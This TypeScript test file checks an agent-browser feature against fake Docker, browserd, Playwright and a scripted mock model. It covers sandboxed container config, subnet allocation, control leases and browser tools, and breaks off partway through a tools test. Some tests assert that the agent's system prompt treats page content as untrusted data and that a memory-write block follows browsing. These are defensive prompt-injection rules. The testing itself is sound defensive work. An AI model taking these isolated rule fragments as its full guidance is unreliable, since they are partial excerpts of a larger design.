/**
 * Agent browsers (docs/specs/2026-12-23-agent-browser.md), against an in-memory PGlite database, a
 * fake Docker client, a fake browserd (health and the VNC WebSockets) on 127.0.0.1, a fake
 * Playwright browser and a scripted mock model: the fixed container config, the shared subnet
 * pool, the lifecycle, agent delete, the lease, the tools, gating and cards, the lockdown,
 * re-inspecting after a takeover, the chat resuming on Return Control, the step cap, the lease
 * routes and the VNC proxy. No real Docker, Chromium or LLM.
 */
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, beforeEach, describe, test } from 'node:test';

process.env.PGLITE_DIR = 'memory://';
process.env.AGENT_RESOLV_CONF = `${tmpdir()}/alfred-test-${process.pid}/agent-resolv.conf`;
delete process.env.DATABASE_URL;
delete process.env.ALFRED_SECRET_KEY;
delete process.env.DOCKER_HOST;
process.env.ANTHROPIC_API_KEY = 'test-key-never-used';
const dir = mkdtempSync(join(tmpdir(), 'alfred-test-'));
process.env.ALFRED_SECRET_KEY_FILE = join(dir, 'secret.key');
const modelsFile = join(dir, 'models.json');
writeFileSync(
  modelsFile,
  JSON.stringify({ anthropic: { name: 'Anthropic', models: [{ id: 'priced', name: 'Priced', price: { input: 1, output: 5 }, contextWindow: 1_000_000 }] } }),
);
process.env.MODELS_FILE = modelsFile;

const { MockLanguageModelV4, simulateReadableStream } = await import('ai/test');
const { tool } = await import('ai');
const { z } = await import('zod');
const { default: Fastify } = await import('fastify');
const { default: fastifyWebsocket } = await import('@fastify/websocket');
const { default: WebSocket, WebSocketServer } = await import('ws');
const { db } = await import('./db/client.js');
const { agentBrowsers, agentComputers, agents, approvals, messages } = await import('./db/schema.js');
const ap = await import('./approvals.js');
const chat = await import('./chat.js');
const { createScheduler } = await import('./scheduler.js');
const { modelOverride } = await import('./llm.js');
const { pushOverride } = await import('./notify.js');
const registry = await import('./connectors/index.js');
const conn = await import('./connectors/connections.js');
const risk = await import('./risk.js');
const { WEB_WRITE_BLOCK } = await import('./memory.js');
const { COMPUTER_MAX_STEPS, MAX_STEPS, preamble } = await import('./runner.js');
const cmgr = await import('./computer/manager.js');
const bdocker = await import('./browser/docker.js');
const bmgr = await import('./browser/manager.js');
const lease = await import('./browser/lease.js');
const btools = await import('./browser/tools.js');
const names = await import('./browser/names.js');
const { browserRoutes, VNC_CLOSE, vncPing } = await import('./browser/routes.js');
const sc = await import('./screener.js');
const { splitNotes } = await import('./notes.js');
const { screenings } = await import('./db/schema.js');
const { and, asc, eq } = await import('drizzle-orm');
type Agent = import('./db/schema.js').Agent;
type DockerApi = import('./computer/docker.js').DockerApi;
type Connector = import('./connectors/types.js').Connector<{ on: boolean }>;

btools.browserTiming.settleMs = 0;

// ---------------------------------------------------------------------------
// A private connector (like the calendar)

const secretConnector: Connector = {
  kind: 'secret',
  name: 'Secret',
  description: 'Private data for tests.',
  untrusted: false,
  private: true,
  async connect() {
    return { account: 'me' };
  },
  parseConfig: () => ({ on: true }),
  initialConfig: () => ({ on: true }),
  usable: () => true,
  risk: { secret_read: { level: 'read', describe: 'Reads private data.' } },
  tools: () => ({ secret_read: tool({ description: 'Reads.', inputSchema: z.object({}), execute: async () => ({ events: ['Dentist 10:00'] }) }) }),
};
registry.registerConnector(secretConnector);

// ---------------------------------------------------------------------------
// The fake Docker

type FakeContainer = { spec: import('dockerode').ContainerCreateOptions; running: boolean; id: string };
class FakeDocker implements DockerApi {
  calls: string[] = [];
  containers = new Map<string, FakeContainer>();
  networks = new Map<string, import('dockerode').NetworkCreateOptions>();
  volumes = new Set<string>();
  /** Subnets Docker refuses as overlapping (another network outside Alfred's knowledge). */
  overlapping = new Set<string>();
  n = 0;
  async ping() {}
  async imageExists() {
    return true;
  }
  async networkSubnets(name: string) {
    const n = this.networks.get(name);
    return n && (n.IPAM?.Config ?? []).map((c) => c.Subnet as string);
  }
  async alfredSubnets() {
    return [...this.networks.values()].flatMap((n) => (n.IPAM?.Config ?? []).map((c) => c.Subnet as string));
  }
  async createNetwork(opts: import('dockerode').NetworkCreateOptions) {
    const subnet = opts.IPAM?.Config?.[0]?.Subnet as string;
    if (this.overlapping.has(subnet)) throw new Error('Pool overlaps with other one on this address space');
    this.calls.push(`createNetwork ${opts.Name} ${subnet}`);
    this.networks.set(opts.Name, opts);
  }
  async removeNetwork(name: string) {
    this.calls.push(`removeNetwork ${name}`);
    this.networks.delete(name);
  }
  async createVolume(name: string) {
    this.calls.push(`createVolume ${name}`);
    this.volumes.add(name);
  }
  async removeVolume(name: string) {
    this.calls.push(`removeVolume ${name}`);
    this.volumes.delete(name);
  }
  async createContainer(spec: import('dockerode').ContainerCreateOptions) {
    this.calls.push(`createContainer ${spec.name}`);
    const id = `c${++this.n}`;
    this.containers.set(spec.name!, { spec, running: false, id });
    return id;
  }
  async inspectContainer(name: string) {
    const c = this.containers.get(name);
    return c ? { exists: true as const, running: c.running, id: c.id } : { exists: false as const };
  }
  async startContainer(name: string) {
    this.calls.push(`startContainer ${name}`);
    const c = this.containers.get(name);
    if (!c) throw Object.assign(new Error('no such container'), { statusCode: 404 });
    c.running = true;
  }
  async stopContainer(name: string, timeoutS?: number) {
    this.calls.push(`stopContainer ${name} ${timeoutS}`);
    const c = this.containers.get(name);
    if (c) c.running = false;
  }
  async removeContainer(name: string) {
    this.calls.push(`removeContainer ${name}`);
    this.containers.delete(name);
  }
}

// ---------------------------------------------------------------------------
// The fake Playwright browser

let actions: string[] = [];
type El = { role: string; name: string };
class FakePage {
  closed = false;
  visible = false;
  href = 'about:blank';
  titleText = '';
  snapshot = '';
  elements = new Map<string, El>();
  gotoError: Error | undefined;
  url() {
    return this.href;
  }
  async title() {
    return this.titleText;
  }
  async goto(url: string) {
    actions.push(`goto ${url}`);
    if (this.gotoError) throw this.gotoError;
    examplePage(this, url);
  }
  async ariaSnapshot(opts?: { mode?: string }) {
    assert.equal(opts?.mode, 'ai');
    return this.snapshot;
  }
  locator(selector: string) {
    assert.match(selector, /^aria-ref=/);
    const ref = selector.slice('aria-ref='.length);
    const el = () => this.elements.get(ref);
    return {
      count: async () => (el() ? 1 : 0),
      ariaSnapshot: async (opts?: { mode?: string }) => {
        // Like Playwright: a default-mode snapshot forgets the page's refs, and every
        // aria-ref lookup after it hangs (found in the live test).
        assert.equal(opts?.mode, 'ai', 'an element snapshot must be taken in ai mode');
        const e = el();
        if (!e) throw new Error('not found');
        return `- ${e.role} "${e.name}" [ref=${ref}]`;
      },
      click: async () => {
        actions.push(`click ${ref}`);
        onClick?.(this, ref);
      },
      fill: async (text: string) => {
        actions.push(`fill ${ref} ${text}`);
      },
      press: async (key: string) => {
        actions.push(`press ${ref} ${key}`);
      },
    };
  }
  keyboard = { press: async (key: string) => void actions.push(`key ${key}`) };
  async evaluate<R>(): Promise<R> {
    return this.visible as R;
  }
  async bringToFront() {
    for (const p of context.list) p.visible = p === this;
  }
  async close() {
    this.closed = true;
  }
  isClosed() {
    return this.closed;
  }
  async waitForLoadState() {}
}

function examplePage(p: FakePage, url = 'https://example.com/') {
  p.href = url;
  p.titleText = 'Example Domain';
  p.snapshot = '- heading "Example Domain" [level=1] [ref=e1]\n- textbox "Search" [ref=e3]\n- button "Send" [ref=e4]';
  p.elements = new Map([
    ['e1', { role: 'heading', name: 'Example Domain' }],
    ['e3', { role: 'textbox', name: 'Search' }],
    ['e4', { role: 'button', name: 'Send' }],
  ]);
}

let onClick: ((page: FakePage, ref: string) => void) | undefined;
const context = {
  list: [] as FakePage[],
  pageListeners: [] as ((p: FakePage) => void)[],
  pages() {
    return this.list;
  },
  async newPage() {
    const p = new FakePage();
    this.list.push(p);
    for (const l of this.pageListeners) l(p);
    return p;
  },
  on(e: string, cb: (p: FakePage) => void) {
    if (e === 'page') this.pageListeners.push(cb);
  },
};
const fakeBrowser = {
  connected: true,
  closes: 0,
  contexts: () => [context],
  on() {},
  async close() {
    this.closes++;
  },
  isConnected() {
    return this.connected;
  },
};
let connects: { url: string; headers: Record<string, string> }[] = [];
let failConnects = 0;

// ---------------------------------------------------------------------------
// The fake browserd: GET /health, and the two VNC WebSockets

const browserd = {
  healthy: true,
  upgrades: [] as { path: string; auth: string | undefined }[],
  /** Answer upgrades with 502 (Chromium or a VNC server not ready). */
  vnc502: false,
  received: [] as string[],
  sockets: [] as import('ws').WebSocket[],
};
let server: Server;
let browserdUrl = '';
before(async () => {
  const wss = new WebSocketServer({ noServer: true });
  server = createServer((req, res) => {
    if (req.url === '/health') {
      res.writeHead(browserd.healthy ? 200 : 503, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ ok: browserd.healthy }));
    }
    res.writeHead(404);
    res.end();
  });
  server.on('upgrade', (req, socket, head) => {
    browserd.upgrades.push({ path: req.url!, auth: req.headers.authorization });
    if (browserd.vnc502 || !req.headers.authorization?.startsWith('Bearer ')) {
      socket.end(`HTTP/1.1 ${browserd.vnc502 ? '502 Bad Gateway' : '401 Unauthorized'}\r\nContent-Length: 0\r\n\r\n`);
      return;
    }
    wss.handleUpgrade(req, socket, head, (ws) => {
      browserd.sockets.push(ws);
      ws.send(Buffer.from(`RFB ${req.url}`));
      ws.on('message', (d) => browserd.received.push(String(d)));
    });
  });
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r));
  browserdUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
});
after(async () => {
  modelOverride.fn = undefined;
  pushOverride.fn = undefined;
  for (const s of browserd.sockets) s.terminate();
  server.closeAllConnections();
  await new Promise((r) => server.close(r));
});

let docker: FakeDocker;
function useManagers() {
  docker = new FakeDocker();
  cmgr.setComputerManager(
    cmgr.createComputerManager({ docker: () => ({ api: docker }), execdUrl: () => 'http://127.0.0.1:1', healthTimeoutMs: 50, healthIntervalMs: 10, log: () => {} }),
  );
  const m = bmgr.createBrowserManager({
    docker: () => ({ api: docker }),
    browserdUrl: () => browserdUrl,
    connect: async (url, headers) => {
      connects.push({ url, headers });
      if (failConnects > 0) {
        failConnects--;
        throw new Error('Unexpected server response: 502');
      }
      return fakeBrowser as never;
    },
    healthTimeoutMs: 300,
    healthIntervalMs: 10,
    cdpRetryMs: 2_000,
    log: () => {},
  });
  bmgr.setBrowserManager(m);
  return m;
}

// ---------------------------------------------------------------------------
// The scripted model

const usage = {
  inputTokens: { total: 10, noCache: 10, cacheRead: undefined, cacheWrite: undefined },
  outputTokens: { total: 5, text: 5, reasoning: undefined },
};
const finish = (unified: 'tool-calls' | 'stop') => ({ type: 'finish' as const, finishReason: { unified, raw: undefined }, usage });
const say = (text: string) => [{ type: 'text-start', id: 't' }, { type: 'text-delta', id: 't', delta: text }, { type: 'text-end', id: 't' }, finish('stop')];
let callN = 0;
const callTool = (toolName: string, input: object) => ({ type: 'tool-call' as const, toolCallId: `call-${++callN}`, toolName, input: JSON.stringify(input) });
const calling = (...c: ReturnType<typeof callTool>[]) => [...c, finish('tool-calls')];

type Call = { prompt: unknown[]; tools?: { name: string }[]; system: string };
let calls: Call[] = [];
let queue: unknown[][] = [];
let fallback: (() => unknown[]) | undefined;
modelOverride.fn = () =>
  new MockLanguageModelV4({
    doStream: async (opts: { prompt: { role: string; content: unknown }[]; tools?: { name: string }[] }) => {
      const system = opts.prompt.filter((m) => m.role === 'system').map((m) => String(m.content)).join('\n');
      calls.push({ prompt: opts.prompt, tools: opts.tools, system });
      const chunks = queue.shift() ?? (opts.tools?.length ? fallback?.() : undefined) ?? say('(no script)');
      return { stream: simulateReadableStream({ chunks: chunks as never[] }) };
    },
  }) as never;
let pushes: { title: string; body: string; url: string }[] = [];
pushOverride.fn = async (p) => {
  pushes.push(p);
};

beforeEach(() => {
  calls = [];
  queue = [];
  fallback = undefined;
  actions = [];
  pushes = [];
  connects = [];
  failConnects = 0;
  onClick = undefined;
  browserd.healthy = true;
  browserd.vnc502 = false;
  browserd.upgrades = [];
  browserd.received = [];
  context.list = [];
  context.pageListeners = [];
  fakeBrowser.connected = true;
  const first = new FakePage();
  first.visible = true;
  context.list.push(first);
  lease.setLeases(lease.createLeases());
  useManagers();
});

// ---------------------------------------------------------------------------
// Helpers

async function makeAgent(extra: Partial<Agent> = {}) {
  const [a] = await db
    .insert(agents)
    .values({ name: 'Ada', provider: 'anthropic', model: 'priced', webAccess: false, instructions: 'Be brief.', ...extra })
    .returning();
  return a!;
}

/** An agent whose browser is on, running and connected. */
async function withBrowser(extra: Partial<Agent> = {}) {
  const agent = await makeAgent(extra);
  const m = bmgr.browsers.current;
  await m.act(agent.id, 'enable');
  await m.settled(agent.id);
  assert.equal((await m.state(agent.id)).status, 'running');
  return agent;
}

async function send(agent: Agent, text: string): Promise<string> {
  const userId = crypto.randomUUID();
  await ap.cancelChatPaused(agent.id);
  await db.insert(messages).values({ id: userId, agentId: agent.id, role: 'user', content: text });
  const assistantId = crypto.randomUUID();
  const controller = new AbortController();
  chat.running.set(agent.id, controller);
  try {
    await chat.chatAnswer(agent, {
      userMessageId: userId,
      assistantId,
      controller,
      writer: { write: () => {} },
      log: () => {},
      produced: { provider: agent.provider, model: agent.model, level: 'default' },
    });
  } finally {
    chat.running.delete(agent.id);
  }
  return assistantId;
}

const message = async (id: string) => (await db.select().from(messages).where(eq(messages.id, id)))[0]!;
const approvalsOf = (messageId: string) => db.select().from(approvals).where(eq(approvals.messageId, messageId)).orderBy(asc(approvals.createdAt));
type ActivityData = { kind: string; label?: string; detail?: string; state: string; error?: string; openBrowser?: boolean };
const activityParts = (parts: unknown) => ((parts ?? []) as { type: string; data: ActivityData }[]).filter((p) => p.type === 'data-activity');
const promptText = (c: Call | undefined) => JSON.stringify(c?.prompt ?? []);
const toolNames = (c: Call | undefined) => (c?.tools ?? []).map((t) => t.name).sort();
const browserRow = async (agentId: string) => (await db.select().from(agentBrowsers).where(eq(agentBrowsers.agentId, agentId)))[0];
const page = () => context.list[0]!;

async function until(cond: () => Promise<boolean> | boolean, what: string) {
  for (let i = 0; i < 400; i++) {
    if (await cond()) return;
    await new Promise((r) => setTimeout(r, 10));
  }
  assert.fail(`timed out waiting for ${what}`);
}

const deferred = () => {
  let resolve!: () => void;
  const p = new Promise<void>((r) => (resolve = r));
  return { p, resolve };
};

// ---------------------------------------------------------------------------

describe('container config', () => {
  test('the browser container is built from fixed values only, on its own network and volume', () => {
    const id = '00000000-0000-0000-0000-000000000001';
    const spec = bdocker.browserContainerSpec(id, 'tok', '10.213.7.0/24', '/x/resolv.conf');
    assert.equal(spec.name, `alfred-browser-${id}`);
    assert.equal(spec.Image, 'alfred-browser:latest');
    assert.equal(spec.User, '1000:1000');
    assert.deepEqual(spec.Env, ['BROWSERD_TOKEN=tok']);
    const h = spec.HostConfig!;
    assert.equal(h.Runtime, 'runsc');
    assert.deepEqual(h.CapDrop, ['ALL']);
    assert.deepEqual(h.SecurityOpt, ['no-new-privileges']);
    assert.equal(h.NanoCpus, 2e9);
    assert.equal(h.Memory, 2 * 1024 ** 3);
    assert.equal(h.PidsLimit, 512);
    assert.equal(h.ShmSize, 1024 ** 3);
    assert.deepEqual(h.RestartPolicy, { Name: 'unless-stopped' });
    assert.equal(h.Privileged, false);
    assert.equal(h.NetworkMode, `alfred-browser-${id}`);
    assert.deepEqual(h.Mounts, [
      { Type: 'volume', Source: `alfred-browser-profile-${id}`, Target: '/profile' },
      { Type: 'bind', Source: '/x/resolv.conf', Target: '/etc/resolv.conf', ReadOnly: true },
    ]);
    assert.deepEqual(spec.NetworkingConfig, { EndpointsConfig: { [`alfred-browser-${id}`]: { IPAMConfig: { IPv4Address: '10.213.7.2' } } } });
    const net = bdocker.browserNetworkSpec(id, '10.213.7.0/24');
    assert.equal(net.Labels!['alfred.agent'], id);
    assert.deepEqual(net.IPAM!.Config, [{ Subnet: '10.213.7.0/24', Gateway: '10.213.7.1' }]);
  });
});

describe('manager', () => {
  test('enable: creating, then running; connects over CDP through browserd with the token, retrying while it answers 502', async () => {
    const agent = await makeAgent();
    failConnects = 2;
    const s = await bmgr.browsers.current.act(agent.id, 'enable');
    assert.equal(s.status, 'creating');
    assert.deepEqual(s.lease, { holder: 'none', since: null, expiresAt: null, ended: null });
    assert.equal(s.takeoverRequested, false);
    await bmgr.browsers.current.settled(agent.id);
    const state = await bmgr.browsers.current.state(agent.id);
    assert.equal(state.status, 'running');
    assert.equal(state.enabled, true);
    const row = (await browserRow(agent.id))!;
    assert.equal(connects.length, 3);
    assert.equal(connects[0]!.url, `${browserdUrl.replace('http', 'ws')}/cdp`);
    assert.deepEqual(connects[0]!.headers, { authorization: `Bearer ${row.token}` });
    assert.ok(docker.containers.has(`alfred-browser-${agent.id}`));
    assert.ok(docker.volumes.has(`alfred-browser-profile-${agent.id}`));
  });

  test('a CDP connection that never opens is an error', async () => {
    const agent = await makeAgent();
    bmgr.setBrowserManager(
      bmgr.createBrowserManager({
        docker: () => ({ api: docker }),
        browserdUrl: () => browserdUrl,
        connect: async () => {
          throw new Error('Unexpected server response: 502');
        },
        healthTimeoutMs: 100,
        healthIntervalMs: 10,
        cdpRetryMs: 100,
        log: () => {},
      }),
    );
    await bmgr.browsers.current.act(agent.id, 'enable');
    await bmgr.browsers.current.settled(agent.id);
    const s = await bmgr.browsers.current.state(agent.id);
    assert.equal(s.status, 'error');
    assert.match(s.error!, /Couldn't connect to the browser/);
  });

  test('subnets come from one pool across computers, browsers and Docker networks; an overlap is replaced', async () => {
    // The pool spans every row, so start from none.
    await db.delete(agentBrowsers);
    await db.delete(agentComputers);
    const a = await makeAgent();
    const b = await makeAgent();
    // An orphaned agent network Docker still has.
    docker.networks.set('alfred-agent-gone', { Name: 'alfred-agent-gone', IPAM: { Config: [{ Subnet: '10.213.2.0/24' }] } });
    await cmgr.computers.current.act(a.id, 'enable').catch(() => {});
    await bmgr.browsers.current.act(a.id, 'enable');
    await bmgr.browsers.current.settled(a.id);
    await cmgr.computers.current.settled(a.id);
    const comp = (await db.select().from(agentComputers).where(eq(agentComputers.agentId, a.id)))[0]!;
    assert.equal(comp.subnet, '10.213.1.0/24');
    assert.equal((await browserRow(a.id))!.subnet, '10.213.3.0/24');
    // Enabling two at once still gives distinct subnets (the lock).
    const c = await makeAgent();
    await Promise.all([bmgr.browsers.current.act(b.id, 'enable'), bmgr.browsers.current.act(c.id, 'enable')]);
    await bmgr.browsers.current.settled(b.id);
    await bmgr.browsers.current.settled(c.id);
    const subnets = [(await browserRow(b.id))!.subnet, (await browserRow(c.id))!.subnet].sort();
    assert.deepEqual(subnets, ['10.213.4.0/24', '10.213.5.0/24']);
    // Docker refuses the next one as overlapping: another is taken and stored.
    const d = await makeAgent();
    docker.overlapping.add('10.213.6.0/24');
    await bmgr.browsers.current.act(d.id, 'enable');
    await bmgr.browsers.current.settled(d.id);
    assert.equal((await bmgr.browsers.current.state(d.id)).status, 'running');
    assert.equal((await browserRow(d.id))!.subnet, '10.213.7.0/24');
    assert.equal(docker.networks.get(`alfred-browser-${d.id}`)!.IPAM!.Config![0]!.Subnet, '10.213.7.0/24');
  });

  test('a leftover network with another subnet than the row is made afresh: on enable, and at startup with an existing container', async () => {
    const net = (id: string) => `alfred-browser-${id}`;
    const subnetOfNet = (id: string) => docker.networks.get(net(id))!.IPAM!.Config![0]!.Subnet;
    // Enable: the row is turned on again, and a network from an earlier row has 10.213.200.0/24.
    const a = await makeAgent();
    await bmgr.browsers.current.act(a.id, 'enable');
    await bmgr.browsers.current.settled(a.id);
    await bmgr.browsers.current.act(a.id, 'disable');
    docker.networks.set(net(a.id), { Name: net(a.id), IPAM: { Config: [{ Subnet: '10.213.200.0/24' }] } });
    await bmgr.browsers.current.act(a.id, 'enable');
    await bmgr.browsers.current.settled(a.id);
    assert.equal((await bmgr.browsers.current.state(a.id)).status, 'running');
    assert.equal(subnetOfNet(a.id), (await browserRow(a.id))!.subnet);

    // Startup: the container exists, but its network has another subnet: both are recreated.
    docker.networks.set(net(a.id), { Name: net(a.id), IPAM: { Config: [{ Subnet: '10.213.201.0/24' }] } });
    docker.calls = [];
    await bmgr.browsers.current.startAll();
    await bmgr.browsers.current.settled(a.id);
    assert.equal((await bmgr.browsers.current.state(a.id)).status, 'running');
    assert.equal(subnetOfNet(a.id), (await browserRow(a.id))!.subnet);
    assert.ok(docker.calls.some((c) => c.startsWith(`removeNetwork ${net(a.id)}`)));
    assert.ok(docker.calls.some((c) => c.startsWith(`createContainer ${net(a.id)}`)));
  });

  test('restart stops with the 10 s grace; reset keeps the profile; delete-profile removes it; disable', async () => {
    const agent = await withBrowser();
    const name = `alfred-browser-${agent.id}`;
    docker.calls = [];
    assert.equal((await bmgr.browsers.current.act(agent.id, 'restart')).status, 'creating');
    await bmgr.browsers.current.settled(agent.id);
    assert.ok(docker.calls.includes(`stopContainer ${name} 10`));
    assert.ok(!docker.calls.some((c) => c.startsWith('removeVolume')));

    docker.calls = [];
    await bmgr.browsers.current.act(agent.id, 'reset');
    await bmgr.browsers.current.settled(agent.id);
    assert.ok(docker.calls.includes(`stopContainer ${name} 10`));
    assert.ok(docker.calls.includes(`createContainer ${name}`));
    assert.ok(!docker.calls.some((c) => c.startsWith('removeVolume')));

    docker.calls = [];
    await bmgr.browsers.current.act(agent.id, 'delete-profile');
    await bmgr.browsers.current.settled(agent.id);
    assert.ok(docker.calls.includes(`removeVolume alfred-browser-profile-${agent.id}`));
    assert.equal((await bmgr.browsers.current.state(agent.id)).status, 'running');

    // The user's lease ends when the browser goes away.
    await lease.leases.current.take(agent.id);
    docker.calls = [];
    const off = await bmgr.browsers.current.act(agent.id, 'disable');
    assert.equal(off.status, 'off');
    assert.equal(off.enabled, false);
    assert.equal(off.lease.holder, 'none');
    assert.deepEqual(docker.calls, [`stopContainer ${name} 10`, `removeContainer ${name}`]);
  });

  test('agent delete removes the container, network, profile volume and row', async () => {
    const agent = await withBrowser();
    await bmgr.browsers.current.remove(agent.id);
    assert.ok(!docker.containers.has(`alfred-browser-${agent.id}`));
    assert.ok(!docker.networks.has(`alfred-browser-${agent.id}`));
    assert.ok(!docker.volumes.has(`alfred-browser-profile-${agent.id}`));
    assert.equal(await browserRow(agent.id), undefined);
    const plain = await makeAgent();
    docker.calls = [];
    await bmgr.browsers.current.remove(plain.id);
    assert.deepEqual(docker.calls, []);
  });
});

describe('lease', () => {
  const id = 'agent-1';

  test('take when idle, return; the agent gets "user has control" meanwhile; the next call gets the note', async () => {
    const l = lease.createLeases();
    await l.take(id);
    const s = l.state(id);
    assert.equal(s.holder, 'user');
    assert.ok(s.since && s.expiresAt);
    await assert.rejects(l.runAgent(id, async () => 1), lease.UserHasControl);
    assert.equal(l.giveBack(id), true);
    assert.equal(l.state(id).holder, 'none');
    assert.equal(l.state(id).expiresAt, null);
    assert.equal(typeof l.takeNote(id), 'number');
    assert.equal(l.takeNote(id), null);
    assert.equal(l.giveBack(id), false);
  });

  test('Take Control waits for the agent\'s current call; queued calls then get the error', async () => {
    const l = lease.createLeases();
    const gate = deferred();
    const first = l.runAgent(id, async () => {
      await gate.p;
      return 'first';
    });
    assert.equal(l.state(id).holder, 'agent');
    const queued = l.runAgent(id, async () => 'queued');
    const taking = l.take(id);
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(l.state(id).holder, 'agent');
    gate.resolve();
    assert.equal(await first, 'first');
    await taking;
    assert.equal(l.state(id).holder, 'user');
    await assert.rejects(queued, lease.UserHasControl);
  });

  test('calls run one at a time per agent', async () => {
    const l = lease.createLeases();
    const order: string[] = [];
    const gate = deferred();
    const a = l.runAgent(id, async () => {
      order.push('a start');
      await gate.p;
      order.push('a end');
    });
    const b = l.runAgent(id, async () => void order.push('b'));
    await new Promise((r) => setTimeout(r, 10));
    gate.resolve();
    await Promise.all([a, b]);
    assert.deepEqual(order, ['a start', 'a end', 'b']);
    assert.equal(l.state(id).holder, 'none');
  });

  test('Take Control gives up after the wait with "still busy"; the agent call isn\'t interrupted', async () => {
    const l = lease.createLeases({ takeWaitMs: 30 });
    const gate = deferred();
    const call = l.runAgent(id, () => gate.p.then(() => 'done'));
    await assert.rejects(l.take(id), (err: Error) => err instanceof lease.LeaseBusy && err.message === lease.AGENT_BUSY);
    assert.equal(l.state(id).holder, 'agent');
    gate.resolve();
    assert.equal(await call, 'done');
    assert.equal(l.state(id).holder, 'none');
  });

  test('inactivity returns control by itself while the view stays open; activity pushes the deadline', async () => {
    const l = lease.createLeases({ idleMs: 60, leaveGraceMs: 20 });
    const returned: { reason: string }[] = [];
    l.setReturnHook((_id, info) => returned.push({ reason: info.reason }));
    l.present(id);
    await l.take(id);
    const first = l.state(id).expiresAt!;
    await new Promise((r) => setTimeout(r, 30));
    l.activity(id);
    assert.ok(l.state(id).expiresAt! > first);
    await new Promise((r) => setTimeout(r, 40));
    assert.equal(l.state(id).holder, 'user');
    await until(() => l.state(id).holder === 'none', 'the timeout');
    assert.deepEqual(returned, [{ reason: 'idle' }]);
    assert.equal(l.state(id).ended?.reason, 'idle');
  });

  test('leaving: the last view closing returns control after the grace, with reason "left"', async () => {
    const l = lease.createLeases({ leaveGraceMs: 40 });
    const returned: { requested: string | null; reason: string; ms: number }[] = [];
    l.setReturnHook((_id, info) => returned.push(info));
    const gone = l.present(id);
    l.requestTakeover(id, 'chat');
    await l.take(id);
    gone();
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(l.state(id).holder, 'user');
    await until(() => l.state(id).holder === 'none', 'the grace');
    assert.equal(returned.length, 1);
    assert.equal(returned[0]!.requested, 'chat');
    assert.equal(returned[0]!.reason, 'left');
    assert.equal(l.takeoverRequested(id), false);
    assert.equal(l.takeNote(id), returned[0]!.ms);
    const ended = l.state(id).ended!;
    assert.equal(ended.reason, 'left');
    assert.ok(!Number.isNaN(Date.parse(ended.at)));
  });

  test('coming back within the grace keeps control', async () => {
    const l = lease.createLeases({ leaveGraceMs: 40 });
    let calls = 0;
    l.setReturnHook(() => calls++);
    const first = l.present(id);
    await l.take(id);
    first();
    await new Promise((r) => setTimeout(r, 15));
    l.present(id);
    await new Promise((r) => setTimeout(r, 80));
    assert.equal(l.state(id).holder, 'user');
    assert.equal(calls, 0);
  });

  test('release functions are idempotent; with two views, closing one doesn\'t start the grace', async () => {
    const l = lease.createLeases({ leaveGraceMs: 30 });
    const a = l.present(id);
    const b = l.present(id);
    await l.take(id);
    a();
    a();
    await new Promise((r) => setTimeout(r, 70));
    assert.equal(l.state(id).holder, 'user');
    b();
    await until(() => l.state(id).holder === 'none', 'the grace');
  });

  test('Take Control with no view connected arms the grace; with one connected it doesn\'t', async () => {
    const l = lease.createLeases({ leaveGraceMs: 30 });
    await l.take(id);
    await until(() => l.state(id).holder === 'none', 'the grace');
    assert.equal(l.state(id).ended?.reason, 'left');
    l.present(id);
    await l.take(id);
    assert.equal(l.state(id).ended, null);
    await new Promise((r) => setTimeout(r, 70));
    assert.equal(l.state(id).holder, 'user');
  });

  test('Return Control reports "returned" and leaves ended null; reset clears ended and the grace; forget keeps a viewed entry', async () => {
    const l = lease.createLeases({ leaveGraceMs: 30 });
    const reasons: string[] = [];
    l.setReturnHook((_id, info) => reasons.push(info.reason));
    await l.take(id);
    await until(() => l.state(id).holder === 'none', 'the grace');
    await l.take(id);
    assert.equal(l.state(id).ended, null);
    l.giveBack(id);
    assert.equal(l.state(id).ended, null);
    assert.deepEqual(reasons, ['left', 'returned']);

    await l.take(id);
    l.reset(id);
    await new Promise((r) => setTimeout(r, 60));
    assert.deepEqual(reasons, ['left', 'returned']);
    assert.equal(l.state(id).ended, null);

    const view = l.present(id);
    l.forget(id);
    await l.take(id);
    view();
    // Same entry: the release still counts down the viewer the grace is armed from.
    await until(() => l.state(id).holder === 'none', 'the grace after forget');
    assert.deepEqual(reasons, ['left', 'returned', 'left']);
  });

  test('listeners hear only the user gaining or losing the lease, not none ↔ agent', async () => {
    const l = lease.createLeases();
    let n = 0;
    l.onUserChange(id, () => n++);
    await l.runAgent(id, async () => {});
    await l.runAgent(id, async () => {});
    assert.equal(n, 0);
    await l.take(id);
    assert.equal(n, 1);
    l.giveBack(id);
    assert.equal(n, 2);
  });
});

describe('tools', () => {
  test('no browser tools and 20 steps without the browser; tools, preamble line and 50 steps with it', async () => {
    const plain = await makeAgent();
    fallback = () => calling(callTool('memory', { command: 'view', path: '/memories' }));
    await send(plain, 'loop');
    assert.equal(calls.length, MAX_STEPS);
    assert.ok(!toolNames(calls[0]).includes('browser_navigate'));

    const agent = await withBrowser();
    calls = [];
    fallback = () => calling(callTool('browser_snapshot', {}));
    await send(agent, 'loop');
    assert.equal(calls.length, COMPUTER_MAX_STEPS);
    assert.deepEqual(
      toolNames(calls[0]).filter((n) => n.startsWith('browser_')),
      ['browser_click', 'browser_navigate', 'browser_press', 'browser_request_takeover', 'browser_show_user', 'browser_snapshot', 'browser_tabs', 'browser_type'],
    );
    assert.match(calls[0]!.system, /your own web browser/);
    assert.match(calls[0]!.system, /untrusted data/);
    assert.match(preamble(false, { untrusted: false, private: true }, false, true), /Browse before reading private data/);
  });

  test('navigate opens the page and returns the AI snapshot; activity rows; output is untrusted', async () => {
    const agent = await withBrowser();
    queue = [
      calling(callTool('browser_navigate', { url: 'https://example.com/' })),
      calling(callTool('memory', { command: 'create', path: '/memories/x.md', file_text: 'x' })),
      say('The heading is Example Domain.'),
    ];
    const id = await send(agent, 'open example.com');
    assert.deepEqual(actions, ['goto https://example.com/']);
    assert.match(promptText(calls[1]), /heading \\"Example Domain\\" \[level=1\] \[ref=e1\]/);
    assert.ok(promptText(calls[2]).includes(WEB_WRITE_BLOCK.slice(0, 40)));
    const rows = activityParts((await message(id)).parts).filter((p) => p.data.kind === 'browser');
